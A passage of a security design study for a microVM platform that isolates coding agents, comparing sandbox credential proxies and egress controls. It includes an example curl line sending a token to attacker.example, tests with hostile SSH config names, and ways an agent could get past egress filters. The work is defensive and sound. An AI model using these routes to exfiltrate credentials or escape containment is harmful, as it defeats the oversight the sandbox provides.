`qvm-ls` has `--raw-data`, but no JSON.

**What Qubes does that fenice does not**

- **Per-method access on the management API.** A management VM can be given
  only some Admin API calls on only some targets, for example
  `admin.vm.firewall.Get * source-qube @tag:some-tag allow target=dom0`
  ([Admin API](https://doc.qubes-os.org/en/latest/developer/services/admin-api.html)).
  fenice has one Mac key that can do everything.
- **No networking code in dom0**
  ([architecture](https://doc.qubes-os.org/en/latest/developer/system/architecture.html)).
  fenice's Host runs the NIC driver, DHCP, NAT and nftables. Moving them into
  a network VM is too big for fenice, but THREAT_MODEL.md should name the
  Host network stack as part of what must be trusted.
- **Split GPG**: the key lives in a qube with no network, and each use needs
  consent. The docs admit it "doesn't solve the problem of allowing the user
  to know what is to be signed"
  ([Split GPG](https://doc.qubes-os.org/en/latest/user/security-in-qubes/split-gpg.html)).
  For fenice: a VM's signing key proves "this VM made the commit", not "the
  owner checked it". The docs should not claim more.
- **A named list of security-critical code**
  ([security-critical code](https://doc.qubes-os.org/en/latest/developer/system/security-critical-code.html)).
  fenice can keep one in THREAT_MODEL.md: Firecracker, the jailer, KVM and
  virtio in the Host kernel, nftables, dnsmasq, and the `feniced` code that
  parses VM output.
- **An advisory table.** Their XSA tracker marks each Xen advisory "affects
  Qubes: yes/no"; 130 of 536 did
  ([XSA tracker](https://www.qubes-os.org/security/xsa/)). fenice's weekly
  CVE report (M10) can add a table like this for Firecracker and KVM.

**What they changed.** Qubes dropped Xen PV after four guest-to-host escapes
in PV memory code (XSA-148, 182, 212, 213)
([QSB 30](https://www.qubes-os.org/news/2017/05/02/qsb-30/),
[issue #2185](https://github.com/QubesOS/qubes-issues/issues/2185)), and
prefers PVH because "it does not require QEMU to provide device emulation"
([issue #7517](https://github.com/QubesOS/qubes-issues/issues/7517)).
Firecracker with only virtio devices is already that kind of base.

### 4.2 Agent sandboxes: credentials outside the VM

**Docker Sandboxes (`sbx`)**, one microVM per agent
([first sandbox](https://docs.docker.com/learn/content/run-your-first-sandbox/)):

```
sbx secret set anthropic            # prompts; stored in the OS keychain
sbx secret ls                       # names only
sbx run --clone claude .            # private clone; the host repo stays read-only
sbx policy allow network --sandbox claude-my-app example.com
sbx policy approval ls
```

"A sandbox never puts your real key inside." Claude Code inside runs with an
`apiKeyHelper` that prints `proxy-managed`, and the network proxy puts the
real key on requests "on their way out". With a subscription, "the sign-in
token stays on your machine, not in the sandbox", and the sign-in file inside
holds placeholders. Their "not protected" list
([isolation layers](https://docs.docker.com/ai/sandboxes/security/isolation/))
names "workspace files that run code later": git hooks, CI files, build files,
IDE tasks and AI tool settings. For fenice, every branch the agent pushes and
the Mac later checks out carries such files (`.vscode/tasks.json`,
`.claude/settings.json`, `Makefile`, `package.json` scripts,
`.github/workflows`). THREAT_MODEL.md does not say this yet.

**Vercel Sandbox** (Firecracker): "The credential stays outside the sandbox.
The sandbox firewall adds it to matching requests as they leave." For npm,
the firewall adds `Authorization` only to `GET` and `HEAD`, so "`npm publish`
and other write requests leave the sandbox without credentials". If the
network policy does not allow the credential's host, creation fails
([credentials](https://vercel.com/docs/sandbox/concepts/credentials),
[CLI](https://vercel.com/docs/sandbox/cli-reference)).

**microsandbox** (libkrun): the guest sees `$MSB_<name>`, and the host TLS
proxy swaps in the real value only for allowed hosts
([secrets](https://docs.microsandbox.dev/sdk/python/secrets)). A bug shows the
risk: adding the first secret to an existing sandbox left TLS interception
off, so the placeholder went to the real API without any error
([issue #1422](https://github.com/superradcompany/microsandbox/issues/1422)).
A proxy like this must fail closed, with tests for both create and change.

**E2B** (Firecracker): `allowOut` and `denyOut` match domains by HTTP `Host`
and TLS SNI, and "Other ports use CIDR-based filtering only"; secrets put in
headers by the proxy are "not visible inside the sandbox"
([internet access](https://docs.e2b.dev/sandbox/internet-access)). Their guest
agent was at first open to "anyone with a sandbox ID"; secure access became
the default in SDK 2.0.0 ([secured access](https://e2b.dev/docs/sandbox/secured-access)).
A future fenice guest agent must be authenticated from its first version.

```
e2b sandbox list --state running,paused --format json
```

**Anthropic sandbox-runtime (`srt`)** is a process sandbox, not a VM, but its
limits are stated plainly: allowing "broad domains like `github.com` ... may
allow for data exfiltration", and domain fronting may get past the filter
([README](https://github.com/anthropic-experimental/sandbox-runtime)). An
egress allowlist that contains `github.com` does not stop a VM from sending
code out; it can push to a repository of its own.

**Apple `container`** gives each container its own VM, because "only the host
data each container needs is mounted"
([technical overview](https://github.com/apple/container/blob/main/docs/technical-overview.md)).
Same argument as fenice's one VM per project.

**Modal** (gVisor, so dropped) moved from plain allowlists to "Outbound
Policies" that also inject secrets ([networking](https://modal.com/docs/guide/sandbox-networking)).
The same trend again.

### 4.3 Credentials outside the VM: how it works, and what it would mean for fenice

Today (decision 14, ADR 0007): the CLI gives the VM a fine-grained GitHub
token over SSH, and the VM has its own Claude Code login. The Host never sees
a token. THREAT_MODEL.md section 5 lists both as exposed when the VM is
compromised, until revoked by hand.

The projects above keep the token outside the VM in one of two ways. I read
the code of one project of each kind, at a pinned commit. For Docker `sbx`,
Vercel and E2B the description comes from their documentation only; I did
not look for their source code.

#### Design A: the client asks an explicit proxy (Fly tokenizer)

Code read: [superfly/tokenizer at `6cafe1d`](https://github.com/superfly/tokenizer/tree/6cafe1d230d99b538832914357e9baba5a7cc323)
(2026-11-30, Apache-2.0).

1. Whoever creates the secret encrypts it to the proxy's public key, with a
   NaCl sealed box. The sealed blob holds the token and its rules, for
   example `allowed_hosts` ([`secret.go` line 68](https://github.com/superfly/tokenizer/blob/6cafe1d230d99b538832914357e9baba5a7cc323/secret.go#L68)).
   The client gets only the blob and cannot decrypt it.
2. The client sends **plain HTTP** to the proxy, with the blob in a
   `Proxy-Tokenizer` header and its own password in `Proxy-Authorization`.
   From the [README](https://github.com/superfly/tokenizer/blob/6cafe1d230d99b538832914357e9baba5a7cc323/README.md):

   ```
   conn.get("http://api.stripe.com")      # http, not https: the proxy must read the request
   ```

3. The proxy opens the blob (`box.OpenAnonymous`,
   [`tokenizer.go` line 383](https://github.com/superfly/tokenizer/blob/6cafe1d230d99b538832914357e9baba5a7cc323/tokenizer.go#L383)),
   checks the `Host` header against `allowed_hosts`
   ([`request_validator.go`](https://github.com/superfly/tokenizer/blob/6cafe1d230d99b538832914357e9baba5a7cc323/request_validator.go)),
   adds the real header, deletes the `Proxy-*` headers (line 311), and dials
   the real host **always with TLS** (`tls.DialWithDialer`, line 580). What
   the upstream receives:

   ```
   GET / HTTP/1.1
   Host: api.stripe.com
   Authorization: Bearer my-stripe-api-token
   ```

4. It refuses `CONNECT` (line 225). The comment says why: the check reads the
   `Host` header, but a tunnel goes to whatever the `CONNECT` line names, so a
   client could use a secret against another host.
5. It refuses to dial private, loopback, link-local and unspecified addresses
   (`dialFunc`, from line 515), so it cannot be used to reach the local
   network.
6. The README names the attack the host list stops: a compromised client
   sends the blob to "a service that simply echoes back the request" and
   learns the token.

So the client can *use* the token, but only toward the allowed hosts, and it
never sees it. No CA is needed in the client. The cost: each tool must send
`http://` URLs through the proxy. `git push https://github.com/...` and `gh`
do not do that without changes, so for fenice this design needs wrappers.

#### Design B: a transparent proxy that intercepts TLS (microsandbox; also Docker sbx, Vercel, E2B by their docs)

Code read: [superradcompany/microsandbox at `9b601cf`](https://github.com/superradcompany/microsandbox/tree/9b601cfc58f537ca962b14cd6a695330b437ef3c)
(Apache-2.0).

1. The host side makes a CA for the sandbox
   ([`tls/ca.rs`](https://github.com/superradcompany/microsandbox/blob/9b601cfc58f537ca962b14cd6a695330b437ef3c/crates/network/lib/engine/tls/ca.rs)).
   The guest agent installs it into the system bundle and sets
   `SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE` and `NODE_EXTRA_CA_CERTS`
   ([`agentd/lib/tls.rs`](https://github.com/superradcompany/microsandbox/blob/9b601cfc58f537ca962b14cd6a695330b437ef3c/crates/agentd/lib/tls.rs)).
2. The guest gets a placeholder, such as `$MSB_API_KEY`, in place of the
   secret, and uses its normal tools with `https://` URLs.
3. The proxy reads the TLS ClientHello, takes the SNI, ends the guest's TLS
   with a certificate it makes for that name, and opens its own verified TLS
   connection to the real server
   ([`tls/proxy.rs`](https://github.com/superradcompany/microsandbox/blob/9b601cfc58f537ca962b14cd6a695330b437ef3c/crates/network/lib/engine/tls/proxy.rs),
   lines 1 to 6). Upstream certificates are checked against the host's roots
   by default ([docs/networking/tls.mdx](https://github.com/superradcompany/microsandbox/blob/9b601cfc58f537ca962b14cd6a695330b437ef3c/docs/networking/tls.mdx)).
4. In the decrypted bytes it looks for each placeholder
   ([`secrets/handler.rs`](https://github.com/superradcompany/microsandbox/blob/9b601cfc58f537ca962b14cd6a695330b437ef3c/crates/network/lib/engine/secrets/handler.rs)).
   For a connection whose SNI matches the secret's `allowed_hosts`, it
   replaces the placeholder with the value. It also decodes
   `Authorization: Basic <base64>` and replaces inside it (lines 430 to 445),
   which is the form `git` uses over HTTPS. It checks that the HTTP `Host` or
   HTTP/2 `:authority` matches the SNI.
5. For a connection to any other host, a placeholder in the traffic is a
   violation: the request is blocked, and can be logged or end the sandbox
   (`Block`, `BlockAndLog`, `BlockAndTerminate`). It keeps a short tail of the
   previous write, so a placeholder split across two TCP writes is still
   caught.
6. A secret with `require_tls_identity` is only substituted on connections
   the proxy intercepted itself. It defaults to true
   ([`model/config/builder.rs` line 865](https://github.com/superradcompany/microsandbox/blob/9b601cfc58f537ca962b14cd6a695330b437ef3c/crates/network/lib/model/config/builder.rs#L865)).

So existing tools work unchanged. The example for fenice:

```
fowl$ git push      # git sends: Authorization: Basic base64("x-access-token:$FENICE_GH")
# proxy: SNI is github.com, allowed; decode Basic, swap $FENICE_GH for the real token,
#        re-encode, send over its own TLS connection to github.com
fowl$ curl -H "Authorization: token $FENICE_GH" https://attacker.example/
# proxy: SNI is attacker.example, not allowed; placeholder seen; request blocked and logged
```

The cost is size and parsing. The handler is 3130 lines before its tests and
the TLS relay 776, because it must understand HTTP/1 framing, chunked bodies,
HTTP/2 frames and HPACK headers, and WebSocket upgrades, all written by a
hostile guest. Issue
[#1422](https://github.com/superradcompany/microsandbox/issues/1422) shows how
it fails: interception was left off for a secret added later, and the
placeholder went out unchanged, without an error.

#### What fenice would gain

- A hostile agent cannot copy the token out of the VM. The token dies with the
  VM, or is revoked in one place.
- The token is bound to hosts (both designs), and in a proxy that parses HTTP
  it can also be bound to methods or paths, which a fine-grained token cannot
  express. Vercel adds npm tokens only to `GET` and `HEAD` (section 4.2).
- A stolen laptop disk holds no tokens inside the VM disks.
- A memory snapshot of a suspended VM (#81) holds only placeholders.

#### What it would cost

- **It reverses ADR 0007.** Something outside the VM holds the token. If that
  is on the Host, the Host becomes a token store. Note that the VM disks, with
  their tokens, already sit on the Host's data partition, so a Host
  compromise exposes every token today; the extra exposure is smaller than it
  first looks.
- **The Host parses hostile input.** Design B is a TLS server and an HTTP/1,
  HTTP/2 and WebSocket parser facing a hostile VM. It would have to run
  jailed, one per VM, as its own uid, never inside `feniced`. Design A parses
  only HTTP/1 and refuses `CONNECT`, which is much smaller.
- **A CA inside the VM** (Design B only). Tools with their own CA bundle need
  extra variables; a tool that pins certificates breaks.
- **git over SSH cannot be handled.** Pushes must use HTTPS.
- **The agent can still misuse the token while the VM runs**, for example push
  bad code. The proxy only stops the token from leaving.
- **Unverified for Claude Code.** Docker's docs say the subscription sign-in
  works with placeholders in `sbx`. I did not read how the login refreshes;
  fenice would need to test it.

#### Recommendation

Decide before M05, because the choice changes the token flow, `fenice token`,
the expiry columns in `fenice list`, and M02's network design (the proxy
needs a place in each VM's network namespace). Design A is small enough to
reason about but needs wrappers around `git` and `gh`; Design B works with
every tool but is a large parser facing the attacker. If fenice keeps tokens
in the VM for v1, THREAT_MODEL.md should name both designs and say why they
were not taken.

---

## 5. VMs on the Mac

- **Lima** mounts the home folder read-only by default; until v1.2 it also
  mounted `/tmp/lima` writable; `ssh.forwardAgent` is false by default; ports
  the guest opens on `127.0.0.1` are forwarded to the Mac's `127.0.0.1`
  ([default.yaml at v2.0.0](https://raw.githubusercontent.com/lima-vm/lima/v2.0.0/templates/default.yaml)).
  Lima 2.1 added `limactl shell --sync`, which shows the changes and asks
  before it applies them to the host
  ([AI agents guide](https://lima-vm.io/docs/examples/ai/)):

  ```
  limactl start --mount-none template:default
  limactl shell --sync . default claude "Add error handling to all functions"
  ```

  The same guide puts `GH_TOKEN` in the guest's `~/.bash_profile`, so Lima
  isolates files but not credentials.
- **OrbStack** machines share one kernel, see the Mac's files at `/mnt/mac`,
  can run Mac commands with `mac`, and get the SSH agent forwarded
  automatically ([machines](https://docs.orbstack.dev/machines/)). Even
  `--isolated` machines "aren't a full security boundary"
  ([isolated machines](https://docs.orbstack.dev/machines/isolated)). It is a
  list of what fenice must not do. (fenice uses OrbStack only as its build
  machine, which is fine.)
- **Colima** is built on Lima; nothing extra for fenice.

The idea to take: getting code from a VM to the Mac without GitHub, with a
review step, like `--sync`. In fenice: `fenice fetch fowl` runs `git fetch`
over SSH into a `fenice/fowl/*` remote branch on the Mac, prints
`git diff --stat`, and warns when files that run code later changed.

---

## 6. What fenice does that these projects lack

Keep these, and say them in the docs:

| fenice | The others |
|---|---|
| Pinned SSH host key per VM, written before first boot | Coder, `gh codespace` and DevPod set `StrictHostKeyChecking no` |
| `ForwardAgent no` | DevPod and OrbStack forward the agent by default |
| A signing key made in each VM | Coder copies one user key into every workspace |
| Pinned keys, nothing expires | Talos client certificates expire and lock users out (#9457) |
| Host update needs a confirm from the Mac | Flatcar trusts two minutes of uptime; Fedora CoreOS has no automatic rollback |
| Update images need two signatures (attestation and the Mac's key) | Talos, Flatcar, Fedora CoreOS trust the vendor key alone |
| Host with no shell, from RAM | Fly and Flintlock hosts are normal Linux servers; Qubes dom0 is full Fedora |
| Every new connection and DNS lookup logged on the Host | Sprites logs blocked requests; the dev environment tools log nothing |
| No guest agent | Coder, E2B, Flintlock, Sprites all run code in the guest that the host talks to |
| Hardening proved on every boot (#87) | Bottlerocket's CIS report checks settings, not behavior |

---

## 7. The ideas from earlier discussion, checked

| Idea | What the projects do | In PLAN.md? | Verdict |
|---|---|---|---|
| `--json` on every command | Fly `-j`, Talos `-o json`, Coder `-o json`, `gh --json fields`, E2B `--format json` | No | Yes, M03. One shared flag and a fixed field list, as in `gh codespace list --json name,state`. Warnings go to stderr so stdout stays valid JSON |
| `fenice doctor` | `fly doctor` checks token, agent, network, DNS, API, but exits 0 on failure | No | Yes, M04, when the route and SSH config exist. Exit non-zero on any failed check |
| Write-only secrets (`fly secrets`) | Fly never shows values; `sbx secret ls` lists names only | Partly: tokens go over SSH and the Host never sees them | Yes, M05, as rules: `fenice token` reads from a prompt, never from argv or an environment variable; nothing prints or logs a token; `list` shows expiry only. The stronger form is the proxy design (section 4.3) |
| Read a VM's serial console from the Mac | Talos `dmesg -f`; Fly has no serial console | Yes: `console` with bounded output, M03 | Add: `--follow` and `--tail`, and remove terminal escape sequences before printing, because the output is written by a hostile VM (THREAT_MODEL.md section 2 already warns about OSC 52 for `ssh`). This last point is my inference, not from a source |
| Suspend idle VMs with snapshots | Fly (2 GiB limit, restore once), E2B (about 4 s per GiB to pause) | Issue #81 and `vm-density-and-overcommit.md` | Already designed. The security costs (every secret in RAM written to disk; restore once) are in #81. If tokens move out of the VM (section 4.3), a memory file holds placeholders only, which shrinks this cost |
| More `fenice host` debug commands | Talos `dmesg`, `service`, `logs`, `support`, `pcap`, `get -w` | Only `host logs` (M04) | Yes, M04: `host dmesg`, `host services`, `host support`, and `vm pcap <vm>` for a VM's TAP device. Every one is a read, and each must be refused for a reader role if roles come (Talos GHSA-vpfm) |

---

## 8. Ranked ideas for fenice

Ranked by how much each one lowers risk or cost, per unit of work.
"In PLAN.md" says whether PLAN.md or an open issue already has it.

| # | Idea | Milestone | In PLAN.md? | Main source |
|---|---|---|---|---|
| 1 | **Decide where credentials live.** Either a jailed per-VM proxy outside the VM adds the GitHub token and the Claude login to allowed requests (the VM holds a placeholder), or keep them in the VM for v1 and write the reason and the alternative into THREAT_MODEL.md and an ADR. Section 4.3 | Decide before M05; network room in M02 | No; ADR 0007 says the opposite | [Docker sbx](https://docs.docker.com/learn/content/run-your-first-sandbox/), [Vercel](https://vercel.com/docs/sandbox/concepts/credentials), [Fly tokenizer](https://fly.io/blog/tokenized-tokens/) |
| 2 | **Make every clone unique.** the pre-boot step writes a fresh `/etc/machine-id` and the Base image has no random seed; every VM gets an `entropy` device; a restore beside a running original gets a new SSH host key and machine-id. Test: two VMs from one Base differ | M04 (restore part M06) | No | [random-for-clones.md](https://github.com/firecracker-microvm/firecracker/blob/main/docs/snapshotting/random-for-clones.md) |
| 3 | **Check every value written to `~/.ssh/config.d/fenice`.** Fixed charset for names, no wildcards, one-line host keys, addresses inside `10.200.0.0/16`, only an allowlist of options. Test with a name `*` and a name with a newline and `ProxyCommand` | M04 | No | [GHSA-x932](https://github.com/coder/coder/security/advisories/GHSA-x932-cjjg-377q), [GHSA-9c6q](https://github.com/coder/coder/security/advisories/GHSA-9c6q-59rp-6fcm) |
| 4 | **Auth on every API path, tested per protocol.** One interceptor around every Connect handler, no gRPC reflection, refuse to start on a half-set TLS config, `crypto/subtle` for any compare. Test an unenrolled key over gRPC, gRPC-Web and Connect JSON | M03 | Partly (pinned keys, decision 19) | [flintlock#1237](https://github.com/liquidmetal-dev/flintlock/issues/1237), [#1238](https://github.com/liquidmetal-dev/flintlock/issues/1238) |
| 5 | **Enrollment pins the Host key from the console.** Before enrollment the Host prints its key's pin on the serial console (next to the health line); `fenice` asks the user to compare it before it pins the key. Also: remove a client key, and enroll a new Mac key from the Rescue image | M03 | Partly (enrollment "designed first in milestone 3") | [Talos maintenance mode](https://docs.siderolabs.com/talos/v1.14/configure-your-talos-cluster/system-configuration/insecure), [Talos #9457](https://github.com/siderolabs/talos/discussions/9457) |
| 6 | **`--json` on every command, plus `wait`.** Fixed, documented fields, including the warning fields (token and login expiry, last backup); `fenice wait fowl --state running`; names accept a unique prefix | M03 (expiry fields M05) | No | [fly machine](https://docs.fly.io/flyctl/machine/), [gh codespace list](https://cli.github.com/manual/gh_codespace_list), [Ona CLI](https://ona.com/docs/ona/integrations/cli) |
| 7 | **Threat model: "not protected" list.** Name "files that run code later" in pushed branches, say that an allowlist with `github.com` does not stop exfiltration, name the Host network stack and the code that parses VM output as security-critical | M05 (docs; can start now) | No | [Docker isolation layers](https://docs.docker.com/ai/sandboxes/security/isolation/), [srt](https://github.com/anthropic-experimental/sandbox-runtime), [Qubes](https://doc.qubes-os.org/en/latest/developer/system/security-critical-code.html) |
| 8 | **Firecracker production items with a test each:** `feniced` never passes `--no-seccomp` or `--seccomp-filter`; jailer `--resource-limit fsize=` and `no-file=`; kill a hung Firecracker process; `kvm-pit` in the VM's cgroup; rate limiters on net and block | M02 (jailer), M03 (watcher, limiters) | Partly (jailer, seccomp, cgroups) | [prod-host-setup.md](https://github.com/firecracker-microvm/firecracker/blob/main/docs/prod-host-setup.md) |
| 9 | **`fenice host` debug commands:** `host dmesg`, `host services`, `host support` (one archive, secrets removed, with a test that a known token is absent), `vm pcap` | M04 | Only `host logs` | [talosctl](https://docs.siderolabs.com/talos/v1.13/reference/cli), [Coder support bundle](https://github.com/coder/coder/blob/v2.39.7/docs/support/support-bundle.md) |
| 10 | **`fenice doctor`** for the Mac side: enrollment, route to the VMs, SSH config, `gh` scope `admin:ssh_signing_key`, Host reachable, Host health. Exit non-zero on failure; `--json` | M04 (the `gh` check in M05) | No | [fly doctor](https://docs.fly.io/flyctl/doctor/) |
| 11 | **Per-method roles.** Every RPC declares its role (reader: list, status, logs; admin: the rest), with a table test that a lower role is refused for each method. Gives a safe key for a phone or a monitor | M03 (the table), roles later | No | [Talos RBAC](https://docs.siderolabs.com/talos/v1.9/security/rbac), [GHSA-vpfm](https://github.com/siderolabs/talos/security/advisories/GHSA-vpfm-35qx-jhvw), [Qubes Admin API](https://doc.qubes-os.org/en/latest/developer/services/admin-api.html) |
| 12 | **Write-only secret rules** for `fenice token`: prompt only, never argv or environment, never printed or logged, never written to the Mac's disk | M05 | Partly (token over SSH) | [fly secrets](https://docs.fly.io/apps/secrets), [Fly community thread](https://community.fly.io/t/flyctl-fly-access-token-persisted-to-config-yml/10463) |
| 13 | **`dev.sh` as named steps**, each with its own "already done?" check, a pinned version and checksum, and one timing line per step, so the "second run changes nothing" test names the step that changed | M05 | Partly (idempotent script, CI runs it twice) | [code-server run.sh](https://github.com/coder/registry/blob/7de845374e4cf2493f0a0dbc4671b58bc0a418ee/registry/coder/modules/code-server/run.sh) |
| 14 | **code-server only on `127.0.0.1`**, reached with `ssh -L`. Test: from the Host, `curl http://<vm-ip>:13337` fails | M05 | Partly (code-server "designed first") | [code-server run.sh](https://github.com/coder/registry/blob/7de845374e4cf2493f0a0dbc4671b58bc0a418ee/registry/coder/modules/code-server/run.sh) |
| 15 | **`fenice fetch <vm>`**: commits from the VM to the Mac over SSH, with `git diff --stat`, a warning for files that run code later, and a question before it updates a local branch | M05 | No | [Lima --sync](https://lima-vm.io/docs/examples/ai/), [Docker clone mode](https://docs.docker.com/ai/sandboxes/workflows/git/) |
| 16 | **Show proofs from the Mac.** `fenice host status --json` lists each hardening proof (#87) as PASS or FAIL | M03 | Partly (#87, #96 on the serial console) | [Bottlerocket CIS report](https://bottlerocket.dev/en/os/1.34.x/api/reporting/cis/) |
| 17 | **Only `host confirm` touches the confirm timer.** Test that list, status and any dry run leave it running | M07 | Partly (update tests) | [Talos #14343](https://github.com/siderolabs/talos/issues/14343) |
| 18 | **Restore never overwrites**, and `backup` shows the last tested restore | M06 | No | [Fly volume snapshots](https://docs.fly.io/volumes/snapshots/), [Fly reliability post](https://community.fly.io/t/reliability-its-not-great/11253) |
| 19 | **Store the step of each multi-step operation** (create: clone, write keys, netns, jailer) so a crash halfway resumes at that step | M03 | Partly (reconcile loop, adoption) | [flyd](https://fly.io/blog/carving-the-scheduler-out-of-our-orchestrator/) |
| 20 | **Disk checkpoints before risky agent work**: `fenice checkpoint fowl` (pause, reflink, resume) and restore into a new disk; disk only, never memory | M06 or later | No (backups use the same pause and reflink) | [Sprites](https://fly.io/blog/design-and-implementation/) |
| 21 | **Egress allowlist with presets and live approval**: blocked hosts listed, `fenice egress allow fowl example.com`; match by SNI and `Host`, check the resolved address again | M10 or later | Partly (allowlist "decided later, from the logs") | [Docker sbx](https://docs.docker.com/learn/content/run-your-first-sandbox/), [E2B](https://docs.e2b.dev/sandbox/internet-access) |
| 22 | **Advisory table** for Firecracker and KVM: "affects fenice: yes or no, and why" | M10 | Partly (weekly CVE report) | [Qubes XSA tracker](https://www.qubes-os.org/security/xsa/) |
| 23 | **Suspend idle VMs** with full snapshots | Not set (issue #81) | Yes (#81) | [Fly suspend](https://docs.fly.io/reference/suspend-resume/) |
| 24 | **Dotfiles** with the standard script order, URL checked against an allowlist | Later (or M05 if there is room) | No | [Coder dotfiles](https://github.com/coder/coder/blob/v2.39.7/docs/user-guides/workspace-dotfiles.md) |

---

## 9. Issues I would propose

Not filed. Each would follow the repository's issue form (where the test
runs, done when).

1. **Decide where a VM's credentials live: inside the VM, or in a proxy
   outside it** (ADR, before M05; may change ADR 0007 and decision 14).
   Ideas 1 and 12.
2. **Make each VM unique: machine-id, random seed, entropy device, and new
   identity on restore** (M04, restore part M06). Idea 2.
3. **Check every value written to the SSH config, with tests for hostile
   names** (M04). Idea 3.
4. **feniced: authenticate every API path and protocol, with a test per
   protocol** (M03). Idea 4.
5. **Enrollment: show the Host key's pin on the console; remove a client key;
   re-enroll from the Rescue image** (M03, part of the enrollment design).
   Idea 5.
6. **CLI: `--json` on every command, `wait`, and unique-prefix names** (M03).
   Idea 6.
7. **THREAT_MODEL.md: add what is not protected and the security-critical code
   list** (M05, docs only). Idea 7.
8. **Firecracker production setup: seccomp flags, jailer resource limits,
   hung-process watcher, kvm-pit, rate limiters** (M02 and M03). Idea 8.
9. **`fenice host dmesg`, `host services`, `host support` and `vm pcap`**
   (M04). Idea 9.
10. **`fenice doctor`** (M04). Idea 10.
11. **Declare a role for every RPC, with a table test** (M03). Idea 11.
12. **`dev.sh`: named steps with checks, pinned versions and per-step timing;
    code-server on 127.0.0.1 only** (M05). Ideas 13 and 14.
13. **`fenice fetch <vm>` with a review step** (M05). Idea 15.

Ideas 16 to 24 are small enough to add to existing issues (#87 or #96 for 16,
the M07 update tests for 17, the M06 backup issues for 18 and 20, #81 for 23)
or belong to later milestones.

## Could not verify

- Whether a Fly Sprite checkpoint holds memory or only disk.
- Daytona's auto-stop numbers (only a summary of its SDK docs).
- The content of Ona's OpenAI and shutdown posts (the posts exist).
- The exact `coder config-ssh` output: rebuilt from the source at v2.39.7,
  not run.
- How Claude Code's subscription login refreshes when the VM holds only a
  placeholder (Docker says it works for `sbx`).
- The Coder v2 migration FAQ text (seen only through a search result).
- Whether a plain Firecracker pause (no snapshot), as in fenice's nightly
  backup, leaves the guest clock behind. The snapshot case is documented; the
  pause case should be measured in M06.
